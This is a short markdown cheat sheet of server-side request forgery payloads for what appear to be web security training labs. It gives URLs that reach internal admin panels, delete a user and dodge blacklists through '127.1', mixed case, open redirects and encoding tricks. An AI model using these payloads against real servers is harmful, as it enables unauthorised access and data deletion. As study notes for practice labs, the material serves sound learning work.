# SSRF

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Basic SSRF against the local server | `POST /product/stock`, `stockApi=` | `http://localhost/admin/delete?username=carlos` | Server fetches the URL; `localhost` reaches the blocked admin panel |
| Basic SSRF against another back-end system | `stockApi=` | `http://192.168.0.X:8080/admin` (sweep X) | Back-end can reach internal hosts the client can't |
| Blacklist-based filter bypass | `stockApi=` (blocks localhost/127.0.0.1) | `http://127.1/AdMiN/delete?username=carlos` | `127.1` + mixed case dodge naive string filters |
| Filter bypass via open redirection | `stockApi=` + `path=` | `http://weliketoshop.net/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos` | Allowed host's open redirect forwards to the internal target |

## Notes

Allowlist/filter evasion: `user:pass@host`, `#` fragment, `expected.evil.com`, URL-/double-encoding, and combinations.
